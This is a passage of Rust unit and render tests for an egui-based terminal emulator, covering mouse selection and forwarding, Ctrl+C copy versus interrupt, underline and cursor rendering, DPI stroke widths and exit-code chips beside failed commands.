        let cell = GridPoint::new(GridLine(1), GridColumn(0));
        assert!(defer_click(b.mode(), true, cell).is_none());
        // Press row 1 col 0, drag across "select me please".
        b.start_selection(SelectionType::Simple, 0.0, CELL_H + 1.0);
        b.update_selection(20.0 * CELL_W, CELL_H + 1.0);
        // Claude keeps painting MID-DRAG (spinner/stream redraw).
        b.advance_live(b"\x1b[H\x1b[K  claude TUI frame *\r\n");
        assert!(
            b.selection_text().is_some_and(|t| t.contains("select me please")),
            "the selection survives alt-screen output and copies the row"
        );
    }

    /// The copy-or-interrupt rule under MOUSE_MODE + alt screen: a live
    /// selection turns Ctrl+C into COPY (zero bytes reach the app — an
    /// interrupt would kill a claude generation); without one it stays the
    /// interrupt chord.
    #[test]
    fn ctrl_c_copies_not_interrupts_with_selection() {
        let mut b = claude_like_backend();
        b.start_selection(SelectionType::Simple, 0.0, CELL_H + 1.0);
        b.update_selection(20.0 * CELL_W, CELL_H + 1.0);
        // Output lands between the drag and the Ctrl+C — claude never stops
        // painting, and the selection must still be there to win the verdict.
        b.advance_live(b"\x1b[H\x1b[K  claude TUI frame **\r\n");
        assert!(
            ctrl_c_is_copy(&b),
            "live selection: Ctrl+C copies, never interrupts"
        );
        b.clear_selection();
        assert!(
            !ctrl_c_is_copy(&b),
            "no selection: Ctrl+C is the interrupt chord"
        );
    }

    /// The plain-drag design call, pinned: under MOUSE_MODE an unshifted
    /// press is DEFERRED — a drag becomes a local selection the app never
    /// learns about, and only a zero-travel click (its empty Simple
    /// selection still intact) delivers the press+release pair, together,
    /// at release time. Outside MOUSE_MODE nothing is ever forwarded.
    #[test]
    fn plain_drag_selects_locally_click_still_forwards_in_mouse_mode() {
        let mut b = claude_like_backend();
        let cell = GridPoint::new(GridLine(1), GridColumn(0));
        assert!(
            defer_click(b.mode(), false, cell).is_some(),
            "plain press over a MOUSE_MODE app defers instead of forwarding"
        );
        let plain = backend_with_lines(24, 0);
        assert!(
            defer_click(plain.mode(), false, cell).is_none(),
            "no MOUSE_MODE: no deferred click either — nothing is forwarded"
        );

        // Drag ⇒ non-empty local selection ⇒ the release forwards NOTHING
        // (the release branch only fires the pair on an EMPTY selection).
        b.start_selection(SelectionType::Simple, 0.0, CELL_H + 1.0);
        b.update_selection(8.0 * CELL_W + 2.0, CELL_H + 1.0);
        assert!(
            b.term.selection.as_ref().is_some_and(|s| !s.is_empty()),
            "a real drag is a non-empty selection"
        );

        // Zero-travel click ⇒ the empty press selection releases the pair:
        // SGR press+release at the same cell (?1006 is active), exactly what
        // the immediate forwarding used to send — just together, later.
        b.start_selection(SelectionType::Simple, 0.0, CELL_H + 1.0);
        assert!(b.term.selection.as_ref().is_some_and(|s| s.is_empty()));
        let mut out = Vec::new();
        b.mouse_report(MouseButton::Left, egui::Modifiers::NONE, cell, true, &mut out);
        b.mouse_report(MouseButton::Left, egui::Modifiers::NONE, cell, false, &mut out);
        assert_eq!(out, b"\x1b[<0;1;2M\x1b[<0;1;2m");
    }

    /// Right-click routing completes the mouse-only copy path: a live local
    /// selection flips the right-click from app-forwarding to the context
    /// menu (Copy enabled); Shift always menus; outside MOUSE_MODE the menu
    /// always owns it.
    #[test]
    fn rclick_local_with_selection_forwards_without() {
        let b = claude_like_backend();
        let m = b.mode();
        assert!(
            rclick_forwards(m, false, false),
            "no selection: the app keeps its right-click"
        );
        assert!(
            !rclick_forwards(m, false, true),
            "live selection: right-click opens the menu (Copy)"
        );
        assert!(!rclick_forwards(m, true, false), "Shift always menus");
        let plain = backend_with_lines(24, 0);
        assert!(
            !rclick_forwards(plain.mode(), false, false),
            "no MOUSE_MODE: the menu always owns right-click"
        );
    }

    // ── Render harness (r2-10): one real frame through `show`, returning
    // every painted shape, so colour/decoration/glyph bugs are pinned
    // against what actually reaches the GPU.

    /// A long-lived egui context + the App-owned render state `show` needs.
    /// The widget occupies the backend's grid size at the top-left of a
    /// screen with 200pt of empty space to its right ("off the grid").
    struct Rig {
        ctx: egui::Context,
        glyphs: GlyphCache,
        scratch: RenderScratch,
        bindings: BindingsLayout,
        re: RegexSearch,
        ppp: f32,
        focused: bool,
        cover_line: Option<i32>,
        /// The repaint delay the last frame asked for (MAX = none).
        last_repaint: std::time::Duration,
        /// An open scrollback search.
        search: Option<RegexSearch>,
        /// Block records (non-empty = blocks active: gutter, exit chips).
        recs: Vec<BlockRec>,
        /// Egui time of the next frame (None = egui's own clock).
        time: Option<f64>,
        /// final-a: the composer's upward-editor lift.
        lift: f32,
    }

    impl Rig {
        fn new() -> Self {
            Self {
                ctx: egui::Context::default(),
                glyphs: GlyphCache::default(),
                scratch: RenderScratch::default(),
                bindings: BindingsLayout::default(),
                re: RegexSearch::new(URL_REGEX).expect("static regex"),
                ppp: 1.0,
                focused: true,
                cover_line: None,
                last_repaint: std::time::Duration::MAX,
                search: None,
                recs: Vec::new(),
                time: None,
                lift: 0.0,
            }
        }

        fn widget_size(b: &TermBackend) -> Vec2 {
            Vec2::new(
                b.size.cols as f32 * CELL_W + PAD_L + PAD_R,
                b.size.rows as f32 * CELL_H + PAD_T + PAD_B,
            )
        }

        /// One frame with these input events (and frame-level modifiers).
        fn frame(
            &mut self,
            b: &mut TermBackend,
            events: Vec<egui::Event>,
            modifiers: egui::Modifiers,
        ) -> (TermViewOutput, Vec<Shape>) {
            let size = Self::widget_size(b);
            let raw = egui::RawInput {
                screen_rect: Some(Rect::from_min_size(
                    Pos2::ZERO,
                    size + Vec2::new(200.0, 0.0),
                )),
                events,
                modifiers,
                time: self.time,
                ..Default::default()
            };
            let font = FontId::monospace(14.0);
            let mut out = None;
            let full = self.ctx.run_ui(raw, |ui| {
                self.glyphs.sync(font.clone(), self.ppp);
                let mut child = ui.new_child(
                    egui::UiBuilder::new().max_rect(Rect::from_min_size(Pos2::ZERO, size)),
                );
                let (_, o) = show(
                    &mut child,
                    b,
                    &self.bindings,
                    font.clone(),
                    self.focused,
                    &mut self.re,
                    &mut self.glyphs,
                    &mut self.scratch,
                    self.ppp,
                    self.search.as_mut(),
                    None,
                    (!self.recs.is_empty())
                        .then(|| BlockViewCtx { recs: &self.recs, can_rerun: false }),
                    self.cover_line,
                    ViewOpts {
                        lift: self.lift,
                        ..ViewOpts::default()
                    },
                );
                out = Some(o);
            });
            self.last_repaint = full
                .viewport_output
                .get(&egui::ViewportId::ROOT)
                .map_or(std::time::Duration::MAX, |v| v.repaint_delay);
            let shapes = full.shapes.into_iter().map(|c| c.shape).collect();
            (out.expect("show ran"), shapes)
        }
    }

    /// final-a: the composer's grown editor lifts the content: every row
    /// (the newest output included) moves up by exactly the lift, so the
    /// output the editor would have covered stays in sight above it.
    #[test]
    fn the_editor_lift_moves_the_newest_output_up_by_exactly_the_lift() {
        let mut b = TermBackend::new(GridSize {
            cols: 20,
            rows: 6,
            cell_width: CELL_W,
            cell_height: CELL_H,
        });
        b.advance(b"A\r\nB\r\nC\r\nD\r\nE\r\nZ");
        let mut rig = Rig::new();
        let at = |rig: &mut Rig, b: &mut TermBackend| {
            let shapes = rig.frame(b, Vec::new(), egui::Modifiers::NONE).1;
            glyphs_of(&shapes, "Z").first().map(|t| t.pos.y)
        };
        let y0 = at(&mut rig, &mut b).expect("Z painted");
        rig.lift = 2.0 * CELL_H;
        let y1 = at(&mut rig, &mut b).expect("Z still painted, above the editor");
        assert_eq!(y0 - y1, 2.0 * CELL_H, "up by the lift, no more, no less");
        rig.lift = 0.0;
        assert_eq!(at(&mut rig, &mut b), Some(y0), "back down when the editor shrinks");
    }

    fn paint_frame(b: &mut TermBackend, focused: bool, ppp: f32) -> Vec<Shape> {
        let mut rig = Rig::new();
        rig.focused = focused;
        rig.ppp = ppp;
        rig.frame(b, Vec::new(), egui::Modifiers::NONE).1
    }

    /// Screen position of the centre of grid cell (col, row) — valid for a
    /// full, unshifted screen (the alt-screen fixtures).
    fn cell_pos(col: usize, row: usize) -> Pos2 {
        Pos2::new(
            PAD_L + (col as f32 + 0.5) * CELL_W,
            PAD_T + (row as f32 + 0.5) * CELL_H,
        )
    }

    fn press(pos: Pos2, button: PointerButton, pressed: bool) -> egui::Event {
        egui::Event::PointerButton {
            pos,
            button,
            pressed,
            modifiers: egui::Modifiers::NONE,
        }
    }

    /// The text shapes whose galley spells `text` (glyph colour = the
    /// shape's fallback colour, which the cached PLACEHOLDER galleys take).
    fn glyphs_of<'a>(shapes: &'a [Shape], text: &str) -> Vec<&'a egui::epaint::TextShape> {
        shapes
            .iter()
            .filter_map(|s| match s {
                Shape::Text(t) if t.galley.job.text == text => Some(t),
                _ => None,
            })
            .collect()
    }

    /// Non-text shapes inside the lower half of the cell whose glyph is
    /// `t` — where every underline style lives.
    fn under_glyph<'a>(shapes: &'a [Shape], t: &egui::epaint::TextShape) -> Vec<&'a Shape> {
        let cell = Rect::from_min_size(
            Pos2::new(t.pos.x, t.pos.y + CELL_H / 2.0),
            Vec2::new(CELL_W, CELL_H / 2.0),
        );
        shapes
            .iter()
            .filter(|s| !matches!(s, Shape::Text(_)))
            .filter(|s| {
                let r = s.visual_bounding_rect();
                r.min.x >= cell.min.x - 0.5
                    && r.max.x <= cell.max.x + 0.5
                    && r.min.y >= cell.min.y - 2.0
                    && r.max.y <= cell.max.y + 0.5
            })
            .collect()
    }

    /// BUG (r2-10): `intersects(DIM | DIM_BOLD)` — DIM_BOLD is the mask
    /// DIM|BOLD, so every BOLD cell was drawn at the 66% faint alpha. Bold
    /// must be full-strength (and bright); only SGR 2 dims.
    #[test]
    fn bold_text_renders_full_strength_and_only_faint_dims() {
        let mut b = backend_with_lines(4, 0);
        b.advance(b"\x1b[1mB\x1b[0m\x1b[2mD\x1b[0m\x1b[1;2mX\x1b[0mP");
        let shapes = paint_frame(&mut b, false, 1.0);
        let col = |s: &str| glyphs_of(&shapes, s)[0].fallback_color;
        let theme = &b.theme;
        assert_eq!(col("P"), theme.foreground);
        assert_eq!(col("B").a(), 255, "bold must not be faint: {:?}", col("B"));
        assert_eq!(
            col("B"),
            theme.get_color(theme.bold_variant(Color::Named(NamedColor::Foreground))),
            "bold default fg is the bright slot"
        );
        assert!(col("D").a() < 255, "SGR 2 is faint: {:?}", col("D"));
        assert!(col("X").a() < 255, "bold+faint is still faint: {:?}", col("X"));
    }

    /// The pure colour table behind both passes.
    #[test]
    fn cell_colors_table() {
        let t = super::super::theme::TerminalTheme::default();
        let fg = Color::Named(NamedColor::Red);
        let bg = Color::Named(NamedColor::Background);
        let (f, b) = cell_colors(&t, fg, bg, Flags::empty());
        assert_eq!((f, b), (t.get_color(fg), t.background));
        let (f, _) = cell_colors(&t, fg, bg, Flags::BOLD);
        assert_eq!(f, t.get_color(Color::Named(NamedColor::BrightRed)));
        let (f, _) = cell_colors(&t, fg, bg, Flags::DIM);
        assert_eq!(f, t.get_color(fg).linear_multiply(0.66));
        let (f, b) = cell_colors(&t, fg, bg, Flags::INVERSE);
        assert_eq!((f, b), (t.background, t.get_color(fg)), "reverse video swaps");
    }

    /// BUG (r2-10): only plain SGR 4 drew anything. Double (4:2),
    /// curly (4:3 — neovim/helix diagnostics), dotted (4:4) and dashed
    /// (4:5) underlines rendered as nothing, and the SGR 58 underline
    /// colour was ignored.
    #[test]
    fn every_underline_style_draws_in_its_colour() {
        let mut b = backend_with_lines(4, 0);
        b.advance(
            b"\x1b[4mS\x1b[0m \x1b[4:2mD\x1b[0m \x1b[4:3mC\x1b[0m \x1b[4:4mO\x1b[0m \
              \x1b[4:5mH\x1b[0m \x1b[4:3;58:2::255:0:0mR\x1b[0m N",
        );
        let shapes = paint_frame(&mut b, false, 1.0);
        let fg = b.theme.foreground;
        for (ch, min_shapes) in [("S", 1), ("D", 2), ("C", 1), ("O", 2), ("H", 1)] {
            let t = glyphs_of(&shapes, ch)[0];
            let deco = under_glyph(&shapes, t);
            assert!(
                deco.len() >= min_shapes,
                "{ch}: expected ≥{min_shapes} underline shapes, got {}",
                deco.len()
            );
        }
        // Distinct looks: the double underline is two separate rows.
        let d = under_glyph(&shapes, glyphs_of(&shapes, "D")[0]);
        let ys: Vec<f32> = d.iter().map(|s| s.visual_bounding_rect().min.y).collect();
        assert!(ys.windows(2).any(|w| (w[0] - w[1]).abs() >= 1.0), "{ys:?}");
        // The curl is a stroked path, not a straight bar.
        let c = under_glyph(&shapes, glyphs_of(&shapes, "C")[0]);
        assert!(c.iter().any(|s| matches!(s, Shape::Path(_))), "curl is a wave");
        // SGR 58 colours the underline, not the text.
        let r = glyphs_of(&shapes, "R")[0];
        assert_eq!(r.fallback_color, fg, "the glyph keeps its own colour");
        let red = Color32::from_rgb(255, 0, 0);
        let colours: Vec<Color32> = under_glyph(&shapes, r)
            .iter()
            .filter_map(|s| match s {
                Shape::Path(p) => match p.stroke.color {
                    egui::epaint::ColorMode::Solid(c) => Some(c),
                    _ => None,
                },
                Shape::Rect(rs) => Some(rs.fill),
                _ => None,
            })
            .collect();
        assert!(colours.contains(&red), "underline colour honoured: {colours:?}");
        // Unstyled text stays undecorated.
        assert!(under_glyph(&shapes, glyphs_of(&shapes, "N")[0]).is_empty());
    }

    /// BUG (r2-10): combining marks (`Cell::zerowidth`) were never drawn —
    /// decomposed text (`e` + U+0301, as macOS file names and many
    /// non-Latin scripts arrive) rendered without its accents.
    #[test]
    fn combining_marks_render_on_their_base() {
        let mut b = backend_with_lines(4, 0);
        b.advance("cafe\u{301} \u{2764}\u{FE0F}".as_bytes());
        let shapes = paint_frame(&mut b, false, 1.0);
        assert_eq!(glyphs_of(&shapes, "e\u{301}").len(), 1, "é drawn as one cluster");
        assert_eq!(glyphs_of(&shapes, "e").len(), 0, "never the bare base");
        // Invisible format controls (VS16) are not drawn as boxes.
        assert_eq!(glyphs_of(&shapes, "\u{2764}").len(), 1);
        assert_eq!(glyphs_of(&shapes, "\u{2764}\u{FE0F}").len(), 0);
    }

    /// BUG (r2-10): the continuity-fill pass (scrollback drawn above a
    /// bottom-pinned screen) drew bare glyphs — an underlined row lost its
    /// underline the moment it scrolled up into the fill.
    #[test]
    fn fill_rows_keep_their_decorations() {
        let mut b = backend_with_lines(8, 0);
        b.advance(b"\x1b[4mU\x1b[0m\x1b[9mK\x1b[0m\r\nend\r\n\x1b[2J\x1b[H$ ");
        assert!(b.term.grid().history_size() > 0, "setup: rows went to history");
        let shapes = paint_frame(&mut b, false, 1.0);
        let u = glyphs_of(&shapes, "U");
        assert_eq!(u.len(), 1, "setup: the history row is painted by the fill");
        assert!(!under_glyph(&shapes, u[0]).is_empty(), "underline kept in the fill");
        let k = glyphs_of(&shapes, "K")[0];
        let cell = Rect::from_min_size(k.pos, Vec2::new(CELL_W, CELL_H));
        assert!(
            shapes.iter().any(|s| matches!(s, Shape::Rect(r)
                if cell.contains_rect(r.rect) && r.rect.height() < 3.0)),
            "strikeout kept in the fill"
        );
    }

    /// r3 integration: the unfocused outline is dimmed; an app-requested
    /// HollowBlock on a focused grid keeps full colour.
    #[test]
    fn unfocused_cursor_outline_is_dimmed() {
        let c = Color32::from_rgb(220, 222, 230);
        assert_eq!(hollow_cursor_color(c, true), c);
        let d = hollow_cursor_color(c, false);
        assert!(d.a() < c.a() && d.a() > 0, "dimmed, still visible: {d:?}");
    }

    /// BUG (r2-10): the unfocused (hollow) cursor stroked 1pt — 1.5 device
    /// pixels at 150% scaling, a blurred outline. Whole device pixels now.
    #[test]
    fn hollow_cursor_stroke_is_whole_device_pixels() {
        for ppp in [1.0f32, 1.25, 1.5, 2.0] {
            let mut b = backend_with_lines(4, 0);
            b.advance(b"$ ");
            let shapes = paint_frame(&mut b, false, ppp);
            let w = shapes
                .iter()
                .find_map(|s| match s {
                    Shape::Rect(r) if r.stroke.width > 0.0 => Some(r.stroke.width),
                    _ => None,
                })
                .expect("unfocused cursor outline");
            let dev = w * ppp;
            assert!((dev - dev.round()).abs() < 0.01, "ppp {ppp}: {dev} device px");
        }
    }

    /// Frame pacing (r2-10): the cursor glides only for an in-row jump of
    /// 2..=8 cells on a focused, visible cursor.
    #[test]
    fn cursor_glide_table() {
        let cell = (CELL_W, CELL_H);
        let at = |col: f32, row: f32| (col * CELL_W, row * CELL_H, 0usize);
        let prev = Some((0.0, 0.0, 0usize));
        assert!(cursor_glides(prev, at(4.0, 0.0), cell, true), "word jump glides");
        assert!(!cursor_glides(prev, at(1.0, 0.0), cell, true), "typing step snaps");
        assert!(!cursor_glides(prev, at(3.0, 1.0), cell, true), "a newline snaps");
        assert!(!cursor_glides(prev, at(0.0, 1.0), cell, true), "CR LF snaps");
        assert!(!cursor_glides(prev, at(20.0, 0.0), cell, true), "big jump snaps");
        assert!(!cursor_glides(prev, at(4.0, 0.0), cell, false), "unfocused/covered snaps");
        assert!(!cursor_glides(Some((0.0, 0.0, 3)), at(4.0, 0.0), cell, true), "scrolled");
        assert!(!cursor_glides(None, at(4.0, 0.0), cell, true), "first sighting");
    }

    /// BUG (r2-10, frame pacing): every short line of streamed output moved
    /// the cursor one row down and a few columns over — under the old rule
    /// a glide, i.e. a 70ms burst of full-rate frames per line of a quiet
    /// log. A newline must settle in the frame it lands.
    #[test]
    fn streamed_newline_requests_no_follow_up_frames() {
        // Sparse screen (the pin shifts per line) AND full screen (the
        // cursor stays on the bottom row, hopping a few columns per line).
        for prefill in [0usize, 30] {
            let mut b = backend_with_lines(10, prefill);
            b.advance(b"$ tail -f bot.log\r\ntick 0 abc");
            let mut rig = Rig::new();
            for _ in 0..3 {
                rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE); // settle
            }
            b.advance(b"\r\ntick 1");
            rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
            assert_eq!(
                rig.last_repaint,
                std::time::Duration::MAX,
                "prefill {prefill}: a line of output must not schedule animation frames"
            );
        }
    }

    /// The glide still runs where it helps: a word jump over unchanged text.
    #[test]
    fn word_jump_over_unchanged_text_glides() {
        let mut b = backend_with_lines(10, 0);
        b.advance(b"$ git commit --amend");
        let mut rig = Rig::new();
        for _ in 0..3 {
            rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
        }
        b.advance(b"\x1b[7D"); // readline backward-word: cursor only
        rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
        assert_eq!(rig.last_repaint, std::time::Duration::ZERO, "the glide animates");
    }

    /// BUG (r2-10, input latency): the cursor "snap" was
    /// `animate_value_with_time(.., 0.0)`, which returns the PREVIOUS value
    /// in the frame its target changes. Every echoed keystroke drew the
    /// block cursor one frame late, on the old cell — over the character
    /// just typed, which (not inverted) vanished into the block — and
    /// forced a second frame to fix it. The cursor must land in the frame
    /// the echo does.
    #[test]
    fn cursor_lands_in_the_frame_the_echo_does() {
        let mut b = backend_with_lines(4, 0);
        b.advance(b"$ ab");
        let mut rig = Rig::new();
        for _ in 0..3 {
            rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
        }
        b.advance(b"c"); // the echo of a typed `c`
        let (_, shapes) = rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
        let fg = b.theme.foreground;
        let block = shapes
            .iter()
            .find_map(|s| match s {
                Shape::Rect(r) if r.fill == fg => Some(r.rect),
                _ => None,
            })
            .expect("block cursor");
        let c = glyphs_of(&shapes, "c")[0];
        assert!(
            (block.min.x - (c.pos.x + CELL_W)).abs() < 0.01,
            "cursor sits just after the echoed `c`: block {block:?}, c at {:?}",
            c.pos
        );
        assert_eq!(rig.last_repaint, std::time::Duration::MAX, "no catch-up frame");
    }

    /// BUG (r2-10): a click on a MOUSE_MODE app (claude, htop, vim) with a
    /// pixel of hand jitter across a cell's midpoint turned the press's
    /// empty selection into a one-cell selection, and the deferred click was
    /// swallowed. Click vs drag is pointer travel now.
    #[test]
    fn jittery_click_still_reaches_a_mouse_mode_app() {
        let mut b = claude_like_backend();
        let mut rig = Rig::new();
        let c = cell_pos(3, 1);
        let (p0, p1) = (c - Vec2::new(0.6, 0.0), c + Vec2::new(0.6, 0.0));
        let none = egui::Modifiers::NONE;
        rig.frame(&mut b, vec![egui::Event::PointerMoved(p0)], none);
        let (o, _) = rig.frame(&mut b, vec![press(p0, PointerButton::Primary, true)], none);
        assert!(o.write.is_empty(), "the press is deferred");
        let (o, _) = rig.frame(
            &mut b,
            vec![
                egui::Event::PointerMoved(p1),
                press(p1, PointerButton::Primary, false),
            ],
            none,
        );
        assert_eq!(
            String::from_utf8_lossy(&o.write),
            "\x1b[<0;4;2M\x1b[<0;4;2m",
            "the app gets its click"
        );
        assert!(
            b.term.selection.as_ref().is_none_or(|s| s.is_empty()),
            "no stray one-cell selection is left behind"
        );
        // A real drag is still a local selection the app never sees.
        let far = cell_pos(12, 1);
        rig.frame(&mut b, vec![egui::Event::PointerMoved(c)], none);
        rig.frame(&mut b, vec![press(c, PointerButton::Primary, true)], none);
        let (o, _) = rig.frame(
            &mut b,
            vec![
                egui::Event::PointerMoved(far),
                press(far, PointerButton::Primary, false),
            ],
            none,
        );
        assert!(o.write.is_empty(), "a drag is never forwarded");
        assert!(b.selection_text().is_some_and(|t| !t.is_empty()), "it selected");
    }

    /// r2-07 + r2-10 (wired at the round-2 integration): the view tells the
    /// backend a selection drag is in progress (`selection_held`), so output
    /// streaming meanwhile never clears the selection under the pointer; the
    /// release (or a lost one) un-holds it.
    #[test]
    fn a_drag_in_progress_holds_the_selection_against_output() {
        let mut b = backend_with_lines(24, 10);
        let mut rig = Rig::new();
        let none = egui::Modifiers::NONE;
        let (a, z) = (cell_pos(2, 1), cell_pos(12, 1));
        rig.frame(&mut b, vec![egui::Event::PointerMoved(a)], none);
        rig.frame(&mut b, vec![press(a, PointerButton::Primary, true)], none);
        rig.frame(&mut b, vec![egui::Event::PointerMoved(z)], none);
        assert!(b.selection_held, "mid-drag: held");
        b.advance_live(b"streamed line\r\n");
        assert!(b.selection_text().is_some_and(|t| !t.is_empty()), "output kept the selection");
        rig.frame(&mut b, vec![press(z, PointerButton::Primary, false)], none);
        assert!(!b.selection_held, "released: no longer held");
    }

    /// BUG (r2-10, input latency): `Event::Key` was encoded with the
    /// FRAME-END modifier state. A Ctrl+D pressed and released within one
    /// (busy) frame arrived with Ctrl already up and was dropped; Enter
    /// typed just before Ctrl went down went out as Ctrl+Enter.
    #[test]
    fn key_chords_use_the_modifiers_of_their_own_event() {
        let key = |key: Key, modifiers: egui::Modifiers| egui::Event::Key {
            key,
            physical_key: None,
            pressed: true,
            repeat: false,
            modifiers,
        };
        let mut b = backend_with_lines(4, 0);
        let mut rig = Rig::new();
        rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE); // take focus
        let (o, _) = rig.frame(
            &mut b,
            vec![key(Key::D, egui::Modifiers::CTRL)],
            egui::Modifiers::NONE, // Ctrl already released at frame end
        );
        assert_eq!(o.write, vec![0x04], "Ctrl+D is EOF");
        let (o, _) = rig.frame(
            &mut b,
            vec![key(Key::Enter, egui::Modifiers::NONE)],
            egui::Modifiers::CTRL, // Ctrl went down after the Enter
        );
        assert_eq!(o.write, b"\r", "plain Enter");
    }

    /// BUG (r2-10): a right/middle press forwarded to a MOUSE_MODE app lost
    /// its release when the pointer drifted off the grid before letting
    /// go — the app was left believing the button was still held.
    #[test]
    fn forwarded_button_releases_reach_the_app_off_grid() {
        for (button, code) in [(PointerButton::Secondary, 2), (PointerButton::Middle, 1)] {
            let mut b = claude_like_backend();
            let mut rig = Rig::new();
            let none = egui::Modifiers::NONE;
            let p = cell_pos(2, 1);
            rig.frame(&mut b, vec![egui::Event::PointerMoved(p)], none);
            let (o, _) = rig.frame(&mut b, vec![press(p, button, true)], none);
            let down = String::from_utf8_lossy(&o.write).into_owned();
            assert_eq!(down, format!("\x1b[<{code};3;2M"), "{button:?} press forwarded");
            let off = Pos2::new(Rig::widget_size(&b).x + 100.0, p.y);
            let (o, _) = rig.frame(
                &mut b,
                vec![egui::Event::PointerMoved(off), press(off, button, false)],
                none,
            );
            let up = String::from_utf8_lossy(&o.write).into_owned();
            assert!(
                up.starts_with(&format!("\x1b[<{code};")) && up.ends_with('m'),
                "{button:?} release must reach the app: {up:?}"
            );
        }
    }

    /// BUG (r2-10): at a settled prompt the bottom pin parks the blanked
    /// prompt row just under the bottom edge, so nothing is painted and
    /// `cover` is None — and copy synthesis keyed on `cover`, so Select
    /// All + Copy leaked the raw `PS …>` row. `blanked_line` reports it.
    #[test]
    fn settled_prompt_row_is_reported_blanked_though_not_painted() {
        let mut b = backend_with_lines(6, 0);
        b.advance(b"out\r\nPS C:\\> ");
        let cur = b.term.grid().cursor.point.line.0;
        let mut rig = Rig::new();
        rig.cover_line = Some(cur);
        let (o, _) = rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
        assert!(o.cover.is_none(), "setup: the row is retired below the edge");
        assert_eq!(o.blanked_line, Some(cur));
        rig.cover_line = None;
        let (o, _) = rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
        assert_eq!(o.blanked_line, None, "no cover, nothing blanked");
    }

    /// BUG (r2-10, DPI): the beam/underline cursor bar was `px(edge + 2pt)`
    /// — at 125% that lands on an exact half device pixel, so its width
    /// flipped between 2 and 3 px from column to column. One width, always.
    #[test]
    fn bar_cursor_width_is_stable_across_columns() {
        for (shape, horizontal) in [(b"\x1b[6 q", true), (b"\x1b[4 q", false)] {
            for ppp in [1.25f32, 1.5, 1.75, 2.25] {
                // An off-grid cell width sweeps the bar over many device-
                // pixel positions (the half-pixel tie only bites at some).
                let mut b = TermBackend::new(GridSize {
                    cols: 80,
                    rows: 4,
                    cell_width: 7.3,
                    cell_height: CELL_H,
                });
                b.advance(shape);
                let mut rig = Rig::new();
                rig.ppp = ppp;
                let fg = b.theme.foreground;
                let mut widths = std::collections::BTreeSet::new();
                for col in 0..80 {
                    b.advance(format!("\x1b[1;{}H", col + 1).as_bytes());
                    let (_, shapes) = rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
                    let bar = shapes
                        .iter()
                        .find_map(|s| match s {
                            Shape::Rect(r) if r.fill == fg => Some(r.rect),
                            _ => None,
                        })
                        .expect("cursor bar");
                    let w = if horizontal { bar.width() } else { bar.height() };
                    widths.insert((w * ppp * 100.0).round() as i64);
                }
                assert_eq!(widths.len(), 1, "ppp {ppp}: device widths ×100 {widths:?}");
            }
        }
    }

    /// BUG (r2-10): Ctrl+C over a selection whose text is EMPTY (a drag
    /// across blank rows) wiped the clipboard with "" and never sent the
    /// interrupt.
    #[test]
    fn ctrl_c_over_an_empty_selection_interrupts() {
        let mut b = backend_with_lines(6, 0);
        b.advance(b"x");
        b.start_selection(SelectionType::Simple, 0.0, 3.0 * CELL_H + 1.0);
        b.update_selection(10.0 * CELL_W, 3.0 * CELL_H + 1.0);
        assert_eq!(b.selection_text().as_deref(), Some(""), "setup: empty text");
        assert!(!ctrl_c_is_copy(&b), "nothing to copy: Ctrl+C interrupts");
    }

    /// BUG (r2-10, wide chars): a URL's wide-char spacer cells were copied
    /// into the opened URL as spaces.
    #[test]
    fn link_text_skips_wide_char_spacers() {
        let mut b = backend_with_lines(4, 0);
        b.advance("see https://ja.wikipedia.org/wiki/日本語 ok".as_bytes());
        let mut re = RegexSearch::new(URL_REGEX).expect("static regex");
        let p = GridPoint::new(GridLine(0), GridColumn(10));
        assert_eq!(
            link_url_at(&b, p, &mut re, None).as_deref(),
            Some("https://ja.wikipedia.org/wiki/日本語")
        );
    }

    /// BUG (r2-10): a leftover wheel remainder swallowed the first ticks of
    /// a touchpad turning back the other way.
    #[test]
    fn wheel_reversal_is_not_eaten_by_the_old_remainder() {
        let mut acc = 0.0;
        assert_eq!(wheel_lines(&mut acc, 0.7, 1.0), 0.0);
        let back = wheel_lines(&mut acc, -0.5, 1.0) + wheel_lines(&mut acc, -0.5, 1.0);
        assert_eq!(back, -1.0, "two half-notches back are one line back");
        // Same direction still accumulates, in points too.
        let mut acc = 0.0;
        let fwd: f32 = (0..4).map(|_| wheel_lines(&mut acc, 5.0, 16.0)).sum();
        assert_eq!(fwd, 1.0);
    }

    fn failed_rec(start_off: u64, code: i64) -> BlockRec {
        BlockRec {
            epoch: 1,
            n: 1,
            cmd: ".\\fail.ps1".into(),
            cwd: None,
            exit: Some(code),
            started_ms: 0,
            ended_ms: Some(1),
            start_off,
            end_off: Some(start_off + 10),
            truncated: false,
            shell: 0,
        }
    }

    /// A short failed command on row 0 of an 80-col grid, its block anchor
    /// and record (exit 101) — the main view's failure chrome fixture.
    fn failed_block_backend() -> TermBackend {
        let mut b = backend_with_lines(10, 0);
        b.advance(b"PS C:\\> .\\fail.ps1\r\nboom\r\nPS C:\\> ");
        b.enable_block_scan();
        b.block_feed.as_mut().unwrap().anchors.push(
            crate::gui::term_backend::BlockAnchor { start_off: 10, line: 0, end_line: Some(2) },
        );
        b
    }

    /// The painted exit chip's label shape.
    fn chip_label(shapes: &[Shape]) -> egui::epaint::TextShape {
        let found = glyphs_of(shapes, "\u{2715} 101");
        assert_eq!(found.len(), 1, "one `✕ 101` chip");
        found[0].clone()
    }

    /// r3-10 (judges: "the exit chip floats ~1000-1100px from its block"):
    /// the chip is painted two cells after the command's last glyph, in the
    /// `✕ code` vocabulary of the dashboard and the Blocks panel. It used to
    /// be pinned to the grid's right edge as "exit 101".
    #[test]
    fn exit_chip_paints_beside_the_command() {
        let mut b = failed_block_backend();
        let mut rig = Rig::new();
        rig.recs = vec![failed_rec(10, 101)];
        let (_, shapes) = rig.frame(&mut b, Vec::new(), egui::Modifiers::NONE);
        assert!(glyphs_of(&shapes, "exit 101").is_empty(), "the old vocabulary is gone");
        let label = chip_label(&shapes);
        // `PS C:\> .\fail.ps1` is 18 cells; the chip starts 2 cells later
        // and its label 6pt inside it.
        let want = PAD_L + 20.0 * CELL_W + 6.0;
        assert!(
            (label.pos.x - want).abs() <= 1.0,
            "chip beside the command: label at x={} (want ≈{want})",
